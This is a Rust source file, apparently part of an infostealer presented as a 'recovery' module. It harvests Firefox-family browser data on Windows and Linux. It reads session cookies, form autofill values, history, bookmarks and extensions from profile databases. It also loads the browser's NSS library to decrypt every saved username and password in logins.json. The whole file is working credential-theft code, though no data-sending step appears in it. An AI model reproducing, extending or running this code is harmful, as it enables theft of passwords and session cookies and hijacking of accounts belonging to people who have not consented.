use anyhow::Result;
use shared::models::recovery::{Autofill, Cookie, Credential, History, Bookmark, Extension};
use super::utils::SqliteTempCopy;

#[cfg(any(windows, target_os = "linux"))]
#[repr(C)]
pub struct SECItem {
    pub type_: u32,
    pub data: *mut u8,
    pub len: u32,
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_firefox_cookies(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Cookie>, anyhow::Error> {
    use std::path::Path;
    let cookies_path = Path::new(profile_path).join("cookies.sqlite");
    if !cookies_path.exists() {
        return Err(anyhow::anyhow!("cookies.sqlite not found"));
    }
    let temp_db = std::env::temp_dir().join(format!(
        "{}_cookies_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    
    let temp_copy = SqliteTempCopy::new(&cookies_path.to_string_lossy(), temp_db)?;
    let mut cookies = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare(
            "SELECT host, name, value, path, expiry, isSecure, isHttpOnly FROM moz_cookies",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let host: String = row.get(0).unwrap_or_default();
            let name: String = row.get(1).unwrap_or_default();
            let value: String = row.get(2).unwrap_or_default();
            let path: String = row.get(3).unwrap_or_default();
            let expires_utc: i64 = row.get(4).unwrap_or_default();
            let is_secure: bool = row.get(5).unwrap_or_default();
            let is_httponly: bool = row.get(6).unwrap_or_default();
            if !host.is_empty() && !value.is_empty() {
                cookies.push(Cookie {
                    browser: browser_name.to_string(),
                    host,
                    name,
                    value,
                    path,
                    expires_utc,
                    is_secure,
                    is_httponly,
                });
            }
        }
    }
    Ok(cookies)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_firefox_autofill(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Autofill>, anyhow::Error> {
    use std::path::Path;
    let db_path = Path::new(profile_path).join("formhistory.sqlite");
    if !db_path.exists() {
        return Err(anyhow::anyhow!("Not found"));
    }
    let temp_db = std::env::temp_dir().join(format!(
        "{}_form_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    
    let temp_copy = SqliteTempCopy::new(&db_path.to_string_lossy(), temp_db)?;
    let mut autofill = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare("SELECT fieldname, value FROM moz_formhistory")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let name: String = row.get(0).unwrap_or_default();
            let value: String = row.get(1).unwrap_or_default();
            if !name.is_empty() && !value.is_empty() {
                autofill.push(Autofill {
                    browser: browser_name.to_string(),
                    name,
                    value,
                });
            }
        }
    }
    Ok(autofill)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_firefox_history(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<History>, anyhow::Error> {
    use std::path::Path;
    let db_path = Path::new(profile_path).join("places.sqlite");
    if !db_path.exists() {
        return Err(anyhow::anyhow!("Not found"));
    }
    let temp_db = std::env::temp_dir().join(format!(
        "{}_places_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    
    let temp_copy = SqliteTempCopy::new(&db_path.to_string_lossy(), temp_db)?;
    let mut history = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare(
            "SELECT url, title, visit_count FROM moz_places ORDER BY visit_count DESC LIMIT 500",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let url: String = row.get(0).unwrap_or_default();
            let title: Option<String> = row.get(1).unwrap_or_default();
            let visits: i64 = row.get(2).unwrap_or_default();
            if !url.is_empty() {
                history.push(History {
                    browser: browser_name.to_string(),
                    url,
                    title: title.unwrap_or_default(),
                    visits,
                });
            }
        }
    }
    Ok(history)
}

#[cfg(windows)]
unsafe extern "system" {
    fn SetDllDirectoryW(lpPathName: *const u16) -> i32;
}

#[cfg(windows)]
fn set_dll_directory(path: &std::path::Path) {
    use std::os::windows::ffi::OsStrExt;
    let path_wide: Vec<u16> = path
        .as_os_str()
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();
    unsafe {
        let _ = SetDllDirectoryW(path_wide.as_ptr());
    }
}

#[cfg(windows)]
fn reset_dll_directory() {
    unsafe {
        let _ = SetDllDirectoryW(std::ptr::null());
    }
}

#[cfg(any(windows, target_os = "linux"))]
struct NssGuard {
    _mozglue: Option<libloading::Library>,
    lib: libloading::Library,
    initialized: bool,
}

#[cfg(any(windows, target_os = "linux"))]
impl NssGuard {
    unsafe fn new(mozglue_path: &std::path::Path, nss3_path: &std::path::Path, profile_path: &str) -> Result<Self, anyhow::Error> {
        #[cfg(windows)]
        {
            let browser_dir = nss3_path.parent().ok_or_else(|| anyhow::anyhow!("Failed to get browser directory parent path"))?;
            set_dll_directory(browser_dir);
        }

        let mozglue = unsafe { libloading::Library::new(mozglue_path).ok() };
        let lib = unsafe {
            libloading::Library::new(nss3_path).map_err(|e| {
                #[cfg(windows)]
                reset_dll_directory();
                anyhow::anyhow!("Failed to load nss3: {}", e)
            })?
        };

        #[cfg(windows)]
        reset_dll_directory();

        let nss_init: libloading::Symbol<unsafe extern "C" fn(*const std::ffi::c_char) -> i32> = unsafe {
            lib.get(b"NSS_Init")
                .map_err(|e| anyhow::anyhow!("NSS_Init not found: {}", e))?
        };

        let profile_cstr = std::ffi::CString::new(profile_path.to_string())?;
        if unsafe { nss_init(profile_cstr.as_ptr()) } != 0 {
            tracing::warn!("NSS_Init failed for profile {} (likely a Master Password is set)", profile_path);
            return Err(anyhow::anyhow!(
                "NSS_Init failed (profile might have a Master Password set)"
            ));
        }

        Ok(Self {
            _mozglue: mozglue,
            lib,
            initialized: true,
        })
    }

}

#[cfg(any(windows, target_os = "linux"))]
impl Drop for NssGuard {
    fn drop(&mut self) {
        if self.initialized {
            unsafe {
                if let Ok(nss_shutdown) = self.lib.get::<unsafe extern "C" fn() -> i32>(b"NSS_Shutdown") {
                    let _ = nss_shutdown();
                }
            }
        }
    }
}

#[cfg(any(windows, target_os = "linux"))]
pub fn decrypt_firefox_credentials(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Credential>, anyhow::Error> {
    use base64::{Engine as _, engine::general_purpose::STANDARD};
    use libloading::Symbol;
    use serde_json::Value;
    use std::fs;
    use std::path::Path;

    let logins_path = Path::new(profile_path).join("logins.json");
    if !logins_path.exists() {
        return Err(anyhow::anyhow!("logins.json not found"));
    }

    let get_browser_dir = |browser: &str| -> Option<String> {
        #[cfg(windows)]
        {
            use winreg::RegKey;
            use winreg::enums::*;

            let key_path = match browser {
                _ if browser.contains("Firefox") => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\firefox.exe",
                _ if browser.contains("LibreWolf") => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\librewolf.exe",
                _ if browser.contains("Waterfox") => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\waterfox.exe",
                _ => return None,
            };

            let roots = vec![
                RegKey::predef(HKEY_CURRENT_USER),
                RegKey::predef(HKEY_LOCAL_MACHINE),
            ];

            for root in roots {
                if let Ok(key) = root.open_subkey(key_path) {
                    if let Ok(path) = key.get_value::<String, _>("Path") {
                        return Some(path);
                    }
                    if let Ok(default_val) = key.get_value::<String, _>("")
                        && let Some(parent) = Path::new(&default_val).parent() {
                            return Some(parent.to_string_lossy().to_string());
                        }
                }
            }

            let mut paths = Vec::new();
            let local_appdata = std::env::var("LOCALAPPDATA").unwrap_or_default();

            match browser {
                _ if browser.contains("Firefox") => {
                    paths.push("C:\\Program Files\\Mozilla Firefox".to_string());
                    paths.push("C:\\Program Files (x86)\\Mozilla Firefox".to_string());
                    if !local_appdata.is_empty() {
                        paths.push(format!("{}\\Mozilla Firefox", local_appdata));
                    }
                }
                _ if browser.contains("LibreWolf") => {
                    paths.push("C:\\Program Files\\LibreWolf".to_string());
                    paths.push("C:\\Program Files (x86)\\LibreWolf".to_string());
                    if !local_appdata.is_empty() {
                        paths.push(format!("{}\\LibreWolf", local_appdata));
                    }
                }
                _ if browser.contains("Waterfox") => {
                    paths.push("C:\\Program Files\\Waterfox".to_string());
                    paths.push("C:\\Program Files (x86)\\Waterfox".to_string());
                    if !local_appdata.is_empty() {
                        paths.push(format!("{}\\Waterfox", local_appdata));
                    }
                }
                _ => {}
            }

            for p in paths {
                if Path::new(&p).exists() {
                    return Some(p);
                }
            }
        }
        
        #[cfg(target_os = "linux")]
        {
            let paths = vec![
                "/usr/lib/firefox",
                "/usr/lib64/firefox",
                "/usr/lib/x86_64-linux-gnu/nss",
                "/usr/lib/nss",
                "/usr/lib",
                "/usr/lib64",
                "/opt/firefox",
                "/snap/firefox/current/usr/lib/firefox",
                "/opt/librewolf",
                "/opt/waterfox",
            ];
            
            for p in paths {
                if Path::new(p).join("libnss3.so").exists() {
                    return Some(p.to_string());
                }
            }
        }
        None
    };

    let browser_dir = get_browser_dir(browser_name)
        .ok_or_else(|| anyhow::anyhow!("Browser installation directory not found"))?;

    #[cfg(windows)]
    let (mozglue_name, nss3_name) = ("mozglue.dll", "nss3.dll");
    #[cfg(target_os = "linux")]
    let (mozglue_name, nss3_name) = ("libmozglue.so", "libnss3.so");

    let mozglue_path = Path::new(&browser_dir).join(mozglue_name);
    let nss3_path = Path::new(&browser_dir).join(nss3_name);

    unsafe {
        let nss_guard = NssGuard::new(&mozglue_path, &nss3_path, profile_path)?;

        let pk11sdr_decrypt: Symbol<
            unsafe extern "C" fn(*mut SECItem, *mut SECItem, *mut std::ffi::c_void) -> i32,
        > = nss_guard.lib
            .get(b"PK11SDR_Decrypt")
            .map_err(|e| anyhow::anyhow!("PK11SDR_Decrypt not found: {}", e))?;

        let content = fs::read_to_string(&logins_path)?;
        let json: Value = serde_json::from_str(&content)?;

        let mut creds = Vec::new();

        if let Some(logins) = json["logins"].as_array() {
            for login in logins {
                let hostname = login["hostname"].as_str().unwrap_or_default().to_string();
                let enc_username_b64 = login["encryptedUsername"].as_str().unwrap_or_default();
                let enc_password_b64 = login["encryptedPassword"].as_str().unwrap_or_default();

                if hostname.is_empty() || enc_username_b64.is_empty() || enc_password_b64.is_empty()
                {
                    continue;
                }

                if let (Ok(mut u_bytes), Ok(mut p_bytes)) = (
                    STANDARD.decode(enc_username_b64),
                    STANDARD.decode(enc_password_b64),
                ) {
                    let mut in_user = SECItem {
                        type_: 0,
                        data: u_bytes.as_mut_ptr(),
                        len: u_bytes.len() as u32,
                    };
                    let mut out_user = SECItem {
                        type_: 0,
                        data: std::ptr::null_mut(),
                        len: 0,
                    };

                    let mut in_pass = SECItem {
                        type_: 0,
                        data: p_bytes.as_mut_ptr(),
                        len: p_bytes.len() as u32,
                    };
                    let mut out_pass = SECItem {
                        type_: 0,
                        data: std::ptr::null_mut(),
                        len: 0,
                    };

                    if pk11sdr_decrypt(&mut in_user, &mut out_user, std::ptr::null_mut()) == 0
                        && pk11sdr_decrypt(&mut in_pass, &mut out_pass, std::ptr::null_mut()) == 0 {
                            let dec_user = String::from_utf8_lossy(std::slice::from_raw_parts(
                                out_user.data,
                                out_user.len as usize,
                            ))
                            .into_owned();
                            let dec_pass = String::from_utf8_lossy(std::slice::from_raw_parts(
                                out_pass.data,
                                out_pass.len as usize,
                            ))
                            .into_owned();

                            creds.push(Credential {
                                browser: browser_name.to_string(),
                                url: hostname,
                                username: dec_user,
                                password: dec_pass,
                            });
                        }
                }
            }
        }

        Ok(creds)
    }
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_firefox_bookmarks(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Bookmark>, anyhow::Error> {
    use std::path::Path;
    let db_path = Path::new(profile_path).join("places.sqlite");
    if !db_path.exists() {
        return Err(anyhow::anyhow!("places.sqlite not found"));
    }
    let temp_db = std::env::temp_dir().join(format!(
        "{}_bookmarks_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    
    let temp_copy = SqliteTempCopy::new(&db_path.to_string_lossy(), temp_db)?;
    let mut bookmarks = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare(
            "SELECT moz_places.url, moz_bookmarks.title \
             FROM moz_bookmarks \
             JOIN moz_places ON moz_bookmarks.fk = moz_places.id \
             WHERE moz_bookmarks.type = 1 AND moz_places.url IS NOT NULL",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let url: String = row.get(0).unwrap_or_default();
            let title: Option<String> = row.get(1).unwrap_or_default();
            let name = title.unwrap_or_default();
            
            if !url.is_empty() {
                bookmarks.push(Bookmark {
                    browser: browser_name.to_string(),
                    name,
                    url,
                });
            }
        }
    }
    Ok(bookmarks)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_firefox_extensions(
    profile_path: &str,
    browser_name: &str,
) -> Result<Vec<Extension>, anyhow::Error> {
    use std::path::Path;
    use serde_json::Value;

    let extensions_path = Path::new(profile_path).join("extensions.json");
    if !extensions_path.exists() {
        return Err(anyhow::anyhow!("extensions.json not found"));
    }

    let content = std::fs::read_to_string(extensions_path)?;
    let json: Value = serde_json::from_str(&content)?;
    
    let mut extensions = Vec::new();
    
    if let Some(addons) = json["addons"].as_array() {
        for addon in addons {
            let default_locale = addon.get("defaultLocale").and_then(|v| v.as_object());
            let name = default_locale.and_then(|l| l.get("name")).and_then(|v| v.as_str())
                .or_else(|| addon.get("name").and_then(|v| v.as_str()))
                .unwrap_or_default()
                .to_string();
                
            let version = addon.get("version").and_then(|v| v.as_str()).unwrap_or_default().to_string();
            
            let description = default_locale.and_then(|l| l.get("description")).and_then(|v| v.as_str())
                .or_else(|| addon.get("description").and_then(|v| v.as_str()))
                .unwrap_or_default()
                .to_string();
            
            if !name.is_empty() {
                extensions.push(Extension {
                    browser: browser_name.to_string(),
                    name,
                    version,
                    description,
                });
            }
        }
    }
    
    Ok(extensions)
}

